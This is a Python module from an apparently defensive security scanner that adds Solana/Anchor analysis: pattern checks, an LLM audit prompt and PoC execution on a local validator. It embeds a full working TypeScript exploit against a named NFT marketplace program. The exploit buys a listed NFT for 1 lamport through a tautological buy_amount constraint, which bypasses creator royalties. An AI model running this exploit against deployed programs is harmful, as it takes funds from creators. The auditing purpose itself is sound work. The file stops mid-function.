"""Solana / Anchor security testing support for VOS.

Adds real support for Rust/Anchor programs that the HTTP-centric pipeline cannot
exercise:

1. Rust/Anchor static analysis (tautological constraints, unchecked accounts,
   remaining-account indexing, unwrap panics).
2. AI-brain (LLM) semantic analysis of instruction handlers with grounded
   line numbers.
3. PoC generation for the Anchor marketplace buy-amount validation bug.
4. Real execution: anchor build -> solana-test-validator with preloaded BPF
   programs -> ts-mocha PoC test -> evidence from the test output.

All findings produced here use the same dict schema as
``integrated_tester.Finding`` so the god-mode orchestrator and the interactive
analyzer can consume them without special cases.
"""

from __future__ import annotations

import asyncio
import json
import logging
import os
import re
import shutil
import signal
import socket
import subprocess
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, Optional

logger = logging.getLogger(__name__)


# =============================================================================
# Vulnerability metadata
# =============================================================================

SOLANA_VULN_META: dict[str, dict[str, str]] = {
    "tautological_constraint": {
        "name": "Tautological Constraint (Missing Business-Logic Validation)",
        "category": "logic_validation",
        "severity": "high",
        "cwe": "CWE-20",
        "impact": (
            "An account validation constraint compares a value to itself, so it "
            "never rejects invalid instruction arguments. An attacker can pass "
            "arbitrary values for amounts the handler trusts (e.g. a marketplace "
            "buy_amount), breaking price/royalty invariants and stealing or "
            "bypassing funds."
        ),
        "kb_query": "business logic validation",
    },
    "unchecked_account": {
        "name": "Unchecked Account Without Validation",
        "category": "access_control",
        "severity": "medium",
        "cwe": "CWE-284",
        "impact": (
            "An UncheckedAccount is forwarded to the instruction without an "
            "Anchor type/owner/signer constraint or a documented CHECK. If the "
            "handler or CPI does not validate it, an attacker can substitute an "
            "arbitrary account (account confusion)."
        ),
        "kb_query": "access control",
    },
    "unchecked_remaining_account": {
        "name": "Unvalidated remaining_accounts Indexing",
        "category": "access_control",
        "severity": "medium",
        "cwe": "CWE-129",
        "impact": (
            "The handler reads/mutates remaining_accounts[0] without verifying "
            "the account address or owner. An attacker can supply a look-alike "
            "account and corrupt state or have the program write to an account it "
            "does not own."
        ),
        "kb_query": "improper validation",
    },
    "unwrap_panic": {
        "name": "Unhandled unwrap() Panic (Program DoS)",
        "category": "availability",
        "severity": "medium",
        "cwe": "CWE-248",
        "impact": (
            "The instruction calls unwrap() on attacker-influenced data. A "
            "malformed input (or metadata field) causes the program to panic, "
            "aborting the transaction; repeated triggering can deny service to "
            "users of the instruction."
        ),
        "kb_query": "denial of service",
    },
}


# =============================================================================
# Target detection / source discovery
# =============================================================================

RUST_SKIP_DIRS = {
    "target", "node_modules", ".git", "dist", "build", "coverage",
    "generated", "clients", "tests", "test", "examples", "benches",
    "__pycache__", ".anchor",
}


def is_solana_target(repo_path: Path | str) -> bool:
    """Return True when *repo_path* looks like a Solana Anchor project."""
    repo = Path(repo_path)
    if (repo / "Anchor.toml").exists():
        return True
    cargo = repo / "Cargo.toml"
    if cargo.exists():
        try:
            if "anchor-lang" in cargo.read_text(encoding="utf-8", errors="ignore"):
                return True
        except OSError:
            pass
    # Fallback: any Rust source declaring an Anchor program
    try:
        for rs in list(repo.rglob("*.rs"))[:200]:
            if "target" in rs.parts or "node_modules" in rs.parts:
                continue
            try:
                if "#[program]" in rs.read_text(encoding="utf-8", errors="ignore"):
                    return True
            except OSError:
                continue
    except OSError:
        pass
    return False


def discover_rust_sources(repo_path: Path | str) -> list[Path]:
    """Return program Rust sources (skipping tests/generated/target)."""
    repo = Path(repo_path)
    results: list[Path] = []
    try:
        for path in sorted(repo.rglob("*.rs")):
            try:
                if not path.is_file():
                    continue
                if any(part in RUST_SKIP_DIRS for part in path.parts):
                    continue
                if path.name.endswith(".min.rs"):
                    continue
                if path.stat().st_size > 1_500_000:
                    continue
                results.append(path)
            except OSError:
                continue
    except OSError as exc:
        logger.warning(f"[SOLANA] Failed to scan {repo}: {exc}")
    return results


# =============================================================================
# Rust source helpers
# =============================================================================

_RUST_FN_RE = re.compile(
    r"^\s*(?:pub(?:\([^)]*\))?\s+)?(?:async\s+)?(?:unsafe\s+)?fn\s+(\w+)\s*[<(]"
)


def _extract_rust_function(
    lines: list[str], line_index: int
) -> tuple[str, str, str]:
    """Return (function_name, full_function, enclosing_header) for a 0-based line."""
    start = None
    fn_name = ""
    for i in range(line_index, max(-1, line_index - 220), -1):
        match = _RUST_FN_RE.match(lines[i])
        if match:
            start = i
            fn_name = match.group(1)
            break

    if start is None:
        # No fn above (e.g. an Anchor accounts-struct constraint): find the
        # handler that follows, else fall back to the file stem later.
        for i in range(line_index, min(len(lines), line_index + 220)):
            match = _RUST_FN_RE.match(lines[i])
            if match:
                start = i
                fn_name = match.group(1)
                break

    if start is None:
        lo = max(0, line_index - 10)
        hi = min(len(lines), line_index + 11)
        return "", "\n".join(lines[lo:hi]), ""

    depth = 0
    seen_brace = False
    end = start
    for i in range(start, min(len(lines), start + 260)):
        stripped = re.sub(r"//.*", "", lines[i])
        opens = stripped.count("{")
        closes = stripped.count("}")
        if opens:
            seen_brace = True
        depth += opens - closes
        end = i
        if seen_brace and depth <= 0 and i >= start:
            break

    return fn_name, "\n".join(lines[start:end + 1]), ""


def _finding(
    *,
    vuln_id: str,
    file_path: Path,
    repo_path: Path,
    line_number: int,
    lines: list[str],
    vulnerable_code: str,
    why: str,
    confidence: float,
    source: str,
    full_function: Optional[str] = None,
    function_name: Optional[str] = None,
    impact: Optional[str] = None,
    severity: Optional[str] = None,
    cwe: Optional[str] = None,
) -> dict:
    meta = SOLANA_VULN_META.get(vuln_id, {})
    fn_name, func_body, _ = _extract_rust_function(lines, max(0, line_number - 1))
    try:
        rel_path = str(file_path.relative_to(repo_path))
    except ValueError:
        rel_path = str(file_path)

    return {
        "id": f"FIND-{uuid.uuid4().hex[:8]}",
        "vuln_id": vuln_id,
        "vuln_name": meta.get("name", vuln_id.replace("_", " ").title()),
        "category": meta.get("category", "unknown"),
        "severity": severity or meta.get("severity", "medium"),
        "cwe": cwe or meta.get("cwe", "CWE-20"),
        "file_path": rel_path,
        "line_number": line_number,
        "function_name": function_name or fn_name or file_path.stem,
        "vulnerable_code": vulnerable_code.strip()[:240],
        "full_function": (full_function if full_function is not None else func_body)[:2000],
        "why_vulnerable": why,
        "security_impact": impact or meta.get("impact", ""),
        "status": "static_only",
        "exploit_payload": "",
        "exploit_method": "",
        "exploit_endpoint": "",
        "exploit_headers": {},
        "test_response": {},
        "exploitation_evidence": [],
        "confidence": confidence,
        "tags": ["solana", "rust", vuln_id, meta.get("severity", severity or "medium")],
        "reproduction_steps": [],
        "source": source,
        "kb_query": meta.get("kb_query", vuln_id.replace("_", " ")),
    }


# =============================================================================
# Static analysis for Rust / Anchor
# =============================================================================

_TAUTOLOGY_PATTERNS = [
    # constraint = args.buy_amount.eq(&args.buy_amount)  (self-comparison)
    re.compile(
        r"constraint\s*=\s*([A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)*)"
        r"\.eq\(\s*&\s*\1\s*\)"
    ),
    re.compile(r"constraint\s*=\s*true\b"),
    re.compile(r"constraint\s*=\s*1\s*==\s*1\b"),
]

_UNCHECKED_ACCOUNT_RE = re.compile(r"pub\s+(\w+)\s*:\s*(?:UncheckedAccount|AccountInfo)(?:<'info>)?")
_REMAINING_INDEX_RE = re.compile(r"remaining_accounts\s*\[\s*\d+\s*\]")
_UNWRAP_RE = re.compile(r"\.unwrap\(\)")


def analyze_rust_static(repo_path: Path | str) -> list[dict]:
    """Pattern-based analysis of Rust/Anchor program sources."""
    repo = Path(repo_path)
    findings: list[dict] = []
    seen: set[tuple[str, str]] = set()

    def add(item: dict):
        key = (item["vuln_id"], item["file_path"])
        if key not in seen:
            seen.add(key)
            findings.append(item)

    for file_path in discover_rust_sources(repo):
        try:
            content = file_path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        if not content.strip():
            continue
        lines = content.split("\n")

        for idx, line in enumerate(lines):
            line_no = idx + 1
            stripped = line.strip()
            if not stripped or stripped.startswith("//"):
                continue

            # 1) Tautological constraints
            for rx in _TAUTOLOGY_PATTERNS:
                if rx.search(line):
                    add(_finding(
                        vuln_id="tautological_constraint",
                        file_path=file_path,
                        repo_path=repo,
                        line_number=line_no,
                        lines=lines,
                        vulnerable_code=stripped,
                        why=(
                            "Constraint expression is always true (it compares a value "
                            "to itself or is a constant), so Anchor's account validation "
                            "never enforces the intended business rule."
                        ),
                        confidence=0.9,
                        source="rust_pattern",
                    ))
                    break

            # 2) Unchecked accounts without a documented CHECK
            m = _UNCHECKED_ACCOUNT_RE.search(line)
            if m:
                window = "\n".join(lines[max(0, idx - 14):idx + 1])
                if "/// CHECK" not in window and "// CHECK" not in window and "#[account(" not in window:
                    add(_finding(
                        vuln_id="unchecked_account",
                        file_path=file_path,
                        repo_path=repo,
                        line_number=line_no,
                        lines=lines,
                        vulnerable_code=stripped,
                        why=(
                            f"Account `{m.group(1)}` is an UncheckedAccount/AccountInfo "
                            "with no CHECK documentation or Anchor constraint; "
                            "ownership, address and data must be validated manually."
                        ),
                        confidence=0.45,
                        source="rust_pattern",
                    ))

            # 3) Unvalidated remaining_accounts indexing
            if _REMAINING_INDEX_RE.search(line):
                add(_finding(
                    vuln_id="unchecked_remaining_account",
                    file_path=file_path,
                    repo_path=repo,
                    line_number=line_no,
                    lines=lines,
                    vulnerable_code=stripped,
                    why=(
                        "remaining_accounts is indexed directly without verifying the "
                        "account key/owner; the caller controls which account sits at "
                        "this position."
                    ),
                    confidence=0.55,
                    source="rust_pattern",
                ))

            # 4) unwrap() panics in program code
            if _UNWRAP_RE.search(line):
                add(_finding(
                    vuln_id="unwrap_panic",
                    file_path=file_path,
                    repo_path=repo,
                    line_number=line_no,
                    lines=lines,
                    vulnerable_code=stripped,
                    why=(
                        "unwrap() panics on Err/None; if the input or account data is "
                        "attacker-influenced the instruction aborts (transaction failure)."
                    ),
                    confidence=0.4,
                    source="rust_pattern",
                ))

    logger.info(f"[SOLANA] Static Rust analysis found {len(findings)} findings")
    return findings


# =============================================================================
# AI-brain analysis (LLM) for Rust / Anchor
# =============================================================================

_AI_PROMPT = """You are a Solana/Anchor security auditor. Analyze this Rust/Anchor source chunk for EXPLOITABLE vulnerabilities.

File: {rel_path}
Lines: {start}-{end}

```rust
{code}
```

Focus on issues that genuinely affect this code:
- missing/incorrect anchor constraints (has_one, constraint=..., seeds/bump, mint/signer/owner checks)
- tautological or always-true constraints, wrong field validated (e.g. amount compared to itself)
- unchecked accounts / remaining_accounts mis-validation
- arbitrary CPI / account confusion / missing signer
- PDA derivation or authority mistakes
- missing amount/price/royalty invariants
- panic/DoS via unwrap on attacker-controlled data

Return ONLY a JSON array (no prose, max 5 items). Each item:
{{"vuln_type": "snake_case_name", "severity": "critical|high|medium|low", "cwe": "CWE-NNN", "line": <absolute line number in file>, "why": "specific reason grounded in this code", "impact": "security impact", "exploit": "how an attacker triggers it"}}

If no real vulnerability exists in this chunk, return []."""


async def analyze_rust_with_ai(
    repo_path: Path | str,
    llm: Any = None,
    max_chunks: int = 4,
    timeout: float = 60.0,
    existing_findings: Optional[list[dict]] = None,
) -> tuple[list[dict], dict]:
    """Run bounded LLM analysis over the highest-risk Rust instruction chunks.

    Returns (new_findings, summary). Findings are validated against real source
    lines; the model cannot fabricate arbitrary file/line locations.
    """
    repo = Path(repo_path)
    summary: dict[str, Any] = {"chunks_analyzed": 0, "attempted": 0, "new_findings": 0}
    if llm is None:
        try:
            from vos.llm.router import LLMRouter

            llm = LLMRouter()
        except Exception as exc:  # pragma: no cover - defensive
            summary["error"] = f"LLM router unavailable: {exc}"
            return [], summary

    sources = discover_rust_sources(repo)
    scored: list[tuple[int, Path, str]] = []
    risk_re = re.compile(
        r"constraint|has_one|seeds\s*=|remaining_accounts|transfer_checked|invoke\(|"
        r"init_if_needed|UncheckedAccount|\.unwrap\(\)|signer",
        re.IGNORECASE,
    )
    for path in sources:
        try:
            content = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        if not content.strip():
            continue
        rel = str(path.relative_to(repo))
        score = len(risk_re.findall(content))
        if "/instructions/" in f"/{rel}":
            score += 25
        if "buy" in rel.lower() or "listing" in rel.lower():
            score += 5
        scored.append((score, path, content))

    scored.sort(key=lambda item: (-item[0], str(item[1])))
    top_files = scored[:max_chunks]

    chunks: list[dict] = []
    for _score, path, content in top_files:
        lines = content.split("\n")
        max_lines = 260
        for start in range(0, len(lines), max_lines):
            chunk_lines = lines[start:start + max_lines]
            if not any(l.strip() for l in chunk_lines):
                continue
            chunks.append({
                "path": path,
                "rel_path": str(path.relative_to(repo)),
                "lines": lines,
                "start": start + 1,
                "end": min(start + max_lines, len(lines)),
                "code": "\n".join(chunk_lines),
            })
            if len(chunks) >= max_chunks:
                break
        if len(chunks) >= max_chunks:
            break

    summary["attempted"] = len(chunks)

    async def analyze_chunk(chunk: dict) -> list[dict]:
        prompt = _AI_PROMPT.format(
            rel_path=chunk["rel_path"],
            start=chunk["start"],
            end=chunk["end"],
            code=chunk["code"],
        )
        try:
            response = await asyncio.wait_for(llm.generate(prompt), timeout=timeout)
        except asyncio.TimeoutError:
            logger.warning(
                f"[SOLANA-AI] LLM timed out after {timeout:.0f}s for {chunk['rel_path']}"
            )
            return []
        except Exception as exc:
            logger.warning(f"[SOLANA-AI] LLM error for {chunk['rel_path']}: {exc}")
            return []
        text = getattr(response, "content", None)
        if not isinstance(text, str):
            text = str(response or "")
        return _parse_solana_ai_response(text, chunk, repo, existing_findings or [])

    try:
        results = await asyncio.gather(*(analyze_chunk(c) for c in chunks))
    except Exception as exc:  # pragma: no cover - defensive
        summary["error"] = str(exc)
        return [], summary

    new_findings: list[dict] = []
    for chunk, items in zip(chunks, results):
        if items:
            summary["chunks_analyzed"] += 1
        new_findings.extend(items)

    summary["new_findings"] = len(new_findings)
    logger.info(
        f"[SOLANA-AI] Analyzed {summary['chunks_analyzed']}/{summary['attempted']} chunks, "
        f"found {len(new_findings)} new findings"
    )
    return new_findings, summary


def _parse_solana_ai_response(
    text: str,
    chunk: dict,
    repo: Path,
    existing_findings: list[dict],
) -> list[dict]:
    """Parse and GROUND the LLM JSON response to real file lines."""
    if not text:
        return []
    cleaned = text.strip()
    if cleaned.startswith("```"):
        cleaned = re.sub(r"^```(?:json)?\s*", "", cleaned)
        cleaned = re.sub(r"\s*```$", "", cleaned)
    start = cleaned.find("[")
    end = cleaned.rfind("]")
    if start == -1 or end <= start:
        return []
    try:
        items = json.loads(cleaned[start:end + 1])
    except (ValueError, TypeError):
        logger.debug("[SOLANA-AI] Response was not valid JSON; ignoring")
        return []
    if not isinstance(items, list):
        return []

    lines: list[str] = chunk["lines"]
    path: Path = chunk["path"]
    rel_path = chunk["rel_path"]
    findings: list[dict] = []

    # Existing static finding locations to avoid duplicate reporting
    existing_positions = {
        (str(f.get("file_path", "")), int(f.get("line_number", 0) or 0))
        for f in existing_findings
    }
    existing_keys = {
        (f.get("vuln_id", ""), str(f.get("file_path", "")))
        for f in existing_findings
    }

    for item in items[:5]:
        if not isinstance(item, dict):
            continue
        try:
            line_no = int(item.get("line", 0))
        except (TypeError, ValueError):
            continue
        if not (chunk["start"] <= line_no <= chunk["end"]):
            continue
        if line_no < 1 or line_no > len(lines):
            continue

        raw_type = str(item.get("vuln_type", "") or "ai_finding").strip().lower()
        vuln_id = re.sub(r"[^a-z0-9]+", "_", raw_type).strip("_") or "ai_finding"
        # Normalize common model wordings onto known ids when they match
        if "tautolog" in vuln_id:
            vuln_id = "tautological_constraint"
        severity = str(item.get("severity", "medium")).lower()
        if severity not in {"critical", "high", "medium", "low"}:
            severity = "medium"
        cwe_raw = str(item.get("cwe", "") or "")
        cwe_match = re.search(r"CWE-\d+", cwe_raw.upper())
        cwe = cwe_match.group(0) if cwe_match else SOLANA_VULN_META.get(vuln_id, {}).get("cwe", "CWE-20")

        why = str(item.get("why", "") or "").strip()[:800]
        impact = str(item.get("impact", "") or "").strip()[:600]
        exploit = str(item.get("exploit", "") or "").strip()[:600]
        if not why:
            continue

        # Skip duplicates of existing findings on the same line/type (or same type/file)
        if (rel_path, line_no) in existing_positions:
            continue
        if (vuln_id, rel_path) in existing_keys and vuln_id in SOLANA_VULN_META:
            continue

        meta = SOLANA_VULN_META.get(vuln_id, {})
        finding = _finding(
            vuln_id=vuln_id,
            file_path=path,
            repo_path=repo,
            line_number=line_no,
            lines=lines,
            vulnerable_code=lines[line_no - 1],
            why=why + (f" Exploit: {exploit}" if exploit else ""),
            confidence=0.78,
            source="ai_analysis",
            impact=impact or meta.get("impact", ""),
            severity=severity,
            cwe=cwe,
        )
        finding["vuln_name"] = meta.get("name", raw_type.replace("_", " ").title())
        finding["kb_query"] = meta.get("kb_query", vuln_id.replace("_", " "))
        findings.append(finding)

    return findings


# =============================================================================
# PoC generation (Anchor marketplace buy-amount validation bug)
# =============================================================================

_WEN_INFO = {
    "wen_new_standard": "wns1gDLt8fgLcGhWi5MqAqgXpwEP1JftKE9eZnXS1HM",
    "wen_royalty_distribution": "diste3nXmK7ddDTs1zb6uday6j4etCa9RChD8fJ1xay",
    "wen_wns_marketplace": "sALEeD9VGNquoGSXvUAKLeVbXdjiPCb3FTuTm1xSLod",
    "wen_transfer_guard": "LockdqYQ9X2kwtWB99ioSbxubAmEi8o9jqYwbXgrrRw",
}


def _is_wen_marketplace_repo(repo: Path) -> bool:
    buy_rs = repo / "programs" / "wen_wns_marketplace" / "src" / "instructions" / "listing" / "buy.rs"
    if not buy_rs.exists():
        return False
    try:
        buy_src = buy_rs.read_text(encoding="utf-8", errors="ignore")
    except OSError:
        return False
    return "FulfillListing" in buy_src and "buy_amount" in buy_src


def _wen_poc_test_source(
    test_name: str,
    buy_amount: int = 1,
    listing_sol: int = 2,
) -> str:
    """Generate a standalone Anchor TS PoC for the tautological buy_amount check.

    The test lists an NFT for ``listing_sol`` SOL, then buys it with
    ``buy_amount`` lamport. The on-chain constraint
    ``args.buy_amount.eq(&args.buy_amount)`` is a tautology, so the buy
    succeeds regardless of the amount; because royalty = floor(buy_amount *
    bps / 10000), a tiny buy_amount makes the royalty ~0 while the seller is
    still paid the full listing amount. Defaults reproduce the original PoC
    (buy_amount=1 lamport, listing=2 SOL); zero-day variants pass different
    amounts to probe the same broken invariant.
    """
    template = r'''import * as anchor from "@coral-xyz/anchor";
import { faker } from "@faker-js/faker";
import { WenNewStandard } from "../target/types/wen_new_standard";
import { WenWnsMarketplace } from "../target/types/wen_wns_marketplace";
import { WenRoyaltyDistribution } from "../target/types/wen_royalty_distribution";
import {
  Keypair,
  LAMPORTS_PER_SOL,
  PublicKey,
  SystemProgram,
  ComputeBudgetProgram,
} from "@solana/web3.js";
import {
  airdrop,
  getApproveAccountPda,
  getDistributionAccountPda,
  getExtraMetasAccountPda,
  getGroupAccountPda,
  getListingAccountPda,
  getManagerAccountPda,
  getMemberAccountPda,
} from "./utils";
import {
  ASSOCIATED_TOKEN_PROGRAM_ID,
  TOKEN_2022_PROGRAM_ID,
  getAccount,
  getAssociatedTokenAddressSync,
} from "@solana/spl-token";
import { expect } from "chai";

describe("__TEST_NAME__", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);
  const { connection, wallet } = provider;

  const wnsProgram = anchor.workspace
    .WenNewStandard as anchor.Program<WenNewStandard>;
  const wenDistributionProgram = anchor.workspace
    .WenRoyaltyDistribution as anchor.Program<WenRoyaltyDistribution>;
  const wenWnsMarketplace = anchor.workspace
    .WenWnsMarketplace as anchor.Program<WenWnsMarketplace>;

  const wnsProgramId = wnsProgram.programId;
  const wenDistributionProgramId = wenDistributionProgram.programId;
  const wenWnsMarketplaceId = wenWnsMarketplace.programId;
  const manager = getManagerAccountPda(wnsProgramId);

  const preflightConfig = {
    skipPreflight: true,
    preflightCommitment: "confirmed" as const,
    commitment: "confirmed" as const,
  };

  before(async () => {
    if (!(await connection.getAccountInfo(manager))) {
      await wnsProgram.methods
        .initManagerAccount()
        .accountsStrict({
          payer: wallet.publicKey,
          manager,
          systemProgram: SystemProgram.programId,
        })
        .rpc(preflightConfig);
    }
  });

  it("exploits tautological buy_amount constraint to bypass royalties", async () => {
    const seller = Keypair.generate();
    const buyer = Keypair.generate();
    const creator1 = Keypair.generate();
    const creator2 = Keypair.generate();

    await airdrop(connection, seller.publicKey, 10 * LAMPORTS_PER_SOL);
    await airdrop(connection, buyer.publicKey, 10 * LAMPORTS_PER_SOL);
    await airdrop(connection, creator1.publicKey, 1 * LAMPORTS_PER_SOL);
    await airdrop(connection, creator2.publicKey, 1 * LAMPORTS_PER_SOL);

    const name = faker.lorem.words({ max: 3, min: 2 });
    const symbol = faker.lorem.word();
    const uri = faker.internet.url();

    const groupMintKeypair = Keypair.generate();
    const memberMintKeypair = Keypair.generate();
    const groupMintPublicKey = groupMintKeypair.publicKey;
    const memberMintPublickey = memberMintKeypair.publicKey;

    const groupMintAuthPublicKey = wallet.publicKey;
    const memberMintAuthPublicKey = seller.publicKey;

    const groupMintTokenAccount = getAssociatedTokenAddressSync(
      groupMintPublicKey,
      groupMintAuthPublicKey,
      false,
      TOKEN_2022_PROGRAM_ID,
    );
    const sellerMemberMintTokenAccount = getAssociatedTokenAddressSync(
      memberMintPublickey,
      memberMintAuthPublicKey,
      false,
      TOKEN_2022_PROGRAM_ID,
    );
    const buyerMemberMintTokenAccount = getAssociatedTokenAddressSync(
      memberMintPublickey,
      buyer.publicKey,
      false,
      TOKEN_2022_PROGRAM_ID,
    );

    const group = getGroupAccountPda(groupMintPublicKey, wnsProgramId);
    const distribution = getDistributionAccountPda(
      groupMintPublicKey,
      PublicKey.default,
      wenDistributionProgramId,
    );
    const member = getMemberAccountPda(memberMintPublickey, wnsProgramId);
    const extraMetasAccount = getExtraMetasAccountPda(
      memberMintPublickey,
      wnsProgramId,
    );
    const approveAccount = getApproveAccountPda(
      memberMintPublickey,
      wnsProgramId,
    );

    const listingAmount = new anchor.BN(__LISTING_SOL__ * LAMPORTS_PER_SOL);
    const royaltyBasisPoints = 1000;
    const buyAmount = new anchor.BN(__BUY_AMOUNT__);
    const royalty = buyAmount
      .mul(new anchor.BN(royaltyBasisPoints))
      .div(new anchor.BN(10_000));

    // 1) Create the WNS group + royalty distribution
    await wnsProgram.methods
      .createGroupAccount({ maxSize: 1, name, symbol, uri })
      .accountsStrict({
        authority: groupMintAuthPublicKey,
        group,
        manager,
        mint: groupMintPublicKey,
        mintTokenAccount: groupMintTokenAccount,
        payer: groupMintAuthPublicKey,
        receiver: groupMintAuthPublicKey,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .signers([groupMintKeypair])
      .rpc(preflightConfig);

    await wenDistributionProgram.methods
      .initializeDistribution(PublicKey.default)
      .accountsStrict({
        payer: groupMintAuthPublicKey,
        groupMint: groupMintPublicKey,
        distributionAccount: distribution,
        systemProgram: SystemProgram.programId,
      })
      .rpc(preflightConfig);

    // 2) Create the member NFT mint with 10% royalties (60/40 creators)
    const ixs = await Promise.all([
      wnsProgram.methods
        .addMintToGroup()
        .accountsStrict({
          authority: groupMintAuthPublicKey,
          mint: memberMintPublickey,
          payer: groupMintAuthPublicKey,
          group,
          manager,
          member,
          systemProgram: SystemProgram.programId,
          tokenProgram: TOKEN_2022_PROGRAM_ID,
        })
        .instruction(),
      wnsProgram.methods
        .addRoyalties({
          creators: [
            { address: creator1.publicKey, share: 60 },
            { address: creator2.publicKey, share: 40 },
          ],
          royaltyBasisPoints,
        })
        .accountsStrict({
          extraMetasAccount,
          authority: memberMintAuthPublicKey,
          mint: memberMintPublickey,
          payer: groupMintAuthPublicKey,
          systemProgram: SystemProgram.programId,
          tokenProgram: TOKEN_2022_PROGRAM_ID,
        })
        .instruction(),
    ]);

    await wnsProgram.methods
      .createMintAccount({ name, symbol, permanentDelegate: null, uri })
      .accountsStrict({
        payer: groupMintAuthPublicKey,
        manager,
        mintTokenAccount: sellerMemberMintTokenAccount,
        authority: memberMintAuthPublicKey,
        mint: memberMintPublickey,
        receiver: memberMintAuthPublicKey,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
        systemProgram: SystemProgram.programId,
      })
      .preInstructions([
        ComputeBudgetProgram.setComputeUnitLimit({ units: 300_000 }),
      ])
      .postInstructions(ixs)
      .signers([memberMintKeypair, seller])
      .rpc(preflightConfig);

    // 3) Seller lists the NFT for 2 SOL
    const listing = getListingAccountPda(
      seller.publicKey,
      memberMintPublickey,
      wenWnsMarketplaceId,
    );
    await wenWnsMarketplace.methods
      .list({ listingAmount, paymentMint: PublicKey.default })
      .accountsStrict({
        listing,
        manager,
        payer: wallet.publicKey,
        seller: seller.publicKey,
        mint: memberMintPublickey,
        sellerTokenAccount: sellerMemberMintTokenAccount,
        systemProgram: SystemProgram.programId,
        wnsProgram: wnsProgramId,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
      })
      .signers([seller])
      .rpc(preflightConfig);

    // 4) EXPLOIT: buy with 1 lamport instead of 2 SOL.
    //    The constraint args.buy_amount.eq(&args.buy_amount) never fails.
    const distributionPreBalance = await connection.getBalance(
      distribution,
      "confirmed",
    );
    const sellerPreBalance = await connection.getBalance(
      seller.publicKey,
      "confirmed",
    );

    await wenWnsMarketplace.methods
      .buy({ buyAmount })
      .accountsStrict({
        approveAccount,
        extraMetasAccount,
        distribution,
        manager,
        listing,
        payer: wallet.publicKey,
        buyer: buyer.publicKey,
        seller: seller.publicKey,
        buyerPaymentTokenAccount: null,
        sellerPaymentTokenAccount: null,
        distributionPaymentTokenAccount: null,
        mint: memberMintPublickey,
        paymentMint: PublicKey.default,
        buyerTokenAccount: buyerMemberMintTokenAccount,
        sellerTokenAccount: sellerMemberMintTokenAccount,
        wnsProgram: wnsProgramId,
        distributionProgram: wenDistributionProgramId,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
        paymentTokenProgram: null,
        systemProgram: SystemProgram.programId,
      })
      .preInstructions([
        ComputeBudgetProgram.setComputeUnitLimit({ units: 300_000 }),
      ])
      .signers([buyer])
      .rpc(preflightConfig);

    const distributionPostBalance = await connection.getBalance(
      distribution,
      "confirmed",
    );
    const sellerPostBalance = await connection.getBalance(
      seller.publicKey,
      "confirmed",
    );
    const sellerDelta = sellerPostBalance - sellerPreBalance;
    const distributionDelta =
      distributionPostBalance - distributionPreBalance;

    const buyerTokenAccountData = await getAccount(
      connection,
      buyerMemberMintTokenAccount,
      "confirmed",
      TOKEN_2022_PROGRAM_ID,
    );

    const evidence = {
      test: "__TEST_NAME__",
      buyAmount: buyAmount.toString(),
      listingAmount: listingAmount.toString(),
      royaltyBasisPoints,
      expectedRoyaltyForBuyAmount: royalty.toString(),
      sellerDeltaLamports: sellerDelta,
      distributionDeltaLamports: distributionDelta,
      buyerNftAmount: buyerTokenAccountData.amount.toString(),
    };
    console.log("VOS_EXPLOIT_EVIDENCE " + JSON.stringify(evidence));

    // The transaction succeeding with buyAmount=1 proves the constraint is a
    // tautology; the seller receiving the full listing amount proves the
    // royalty bypass (creators/distribution receive 0).
    expect(buyerTokenAccountData.amount.toString()).to.eql("1");
    expect(sellerDelta).to.eql(listingAmount.toNumber());
    expect(distributionDelta).to.eql(0);
  });
});
'''
    template = template.replace("__TEST_NAME__", test_name)
    template = template.replace("__BUY_AMOUNT__", str(int(buy_amount)))
    template = template.replace("__LISTING_SOL__", str(int(listing_sol)))
    return template


def build_solana_exploit_spec(
    finding: dict, repo_path: Path | str
) -> Optional[dict]:
    """Create an executable Solana PoC spec for a finding, if supported."""
    repo = Path(repo_path)
    if finding.get("vuln_id") != "tautological_constraint":
        return None
    if not _is_wen_marketplace_repo(repo):
        return None

    finding_id = str(finding.get("id", "poc")).lower().replace("-", "_")
    filename = f"vos_exploit_{finding_id}.test.ts"
    test_name = f"VOS exploit {finding_id}: tautological buy_amount constraint"
    return {
        "kind": "anchor_test",
        "method": "ANCHOR-TEST",
        "endpoint": f"tests/{filename}",
        "payload": (
            "list({listingAmount: 2 SOL}) then buy({buyAmount: 1 lamport}) -> "
            "constraint args.buy_amount.eq(&args.buy_amount) passes; royalty=0; "
            "seller receives full 2 SOL, distribution receives 0"
        ),
        "headers": {},
        "description": (
            "Anchor TS PoC: buys an NFT with buy_amount=1 while listing_amount=2 SOL, "
            "proving the tautological constraint and royalty bypass on localnet"
        ),
        "test_filename": filename,
        "test_source": _wen_poc_test_source(test_name),
        "runner": "solana_test_validator",
    }


# =============================================================================
# Solana PoC execution (anchor build + test validator + ts-mocha)
# =============================================================================

_TRUE_BINARIES_BUILT: set[str] = set()


def _candidate_bin_dirs() -> list[Path]:
    home = Path.home()
    uid = os.getuid()
    dirs = [
        home / ".local" / "share" / "solana" / "install" / "active_release" / "bin",
        home / ".local" / "bin",
        home / ".avm" / "bin",
        home / ".cargo" / "bin",
        Path(f"/tmp/user/{uid}/anchor-tools/bin"),
        Path(f"/tmp/{uid}/anchor-tools/bin"),
        Path("/usr/local/bin"),
    ]
    return dirs


def _solana_env() -> dict[str, str]:
    env = os.environ.copy()
    extra = [str(d) for d in _candidate_bin_dirs() if d.exists()]
    current = env.get("PATH", "")
    env["PATH"] = ":".join(extra + ([current] if current else []))
    return env


def _find_tool(name: str, env: dict[str, str]) -> Optional[str]:
    override = os.environ.get(f"VOS_{name.upper().replace('-', '_')}_BIN")
    if override and Path(override).exists():
        return override
    found = shutil.which(name, path=env.get("PATH"))
    if found:
        return found
    for d in _candidate_bin_dirs():
        candidate = d / name
        if candidate.exists() and os.access(candidate, os.X_OK):
            return str(candidate)
    return None


def _free_port() -> int:
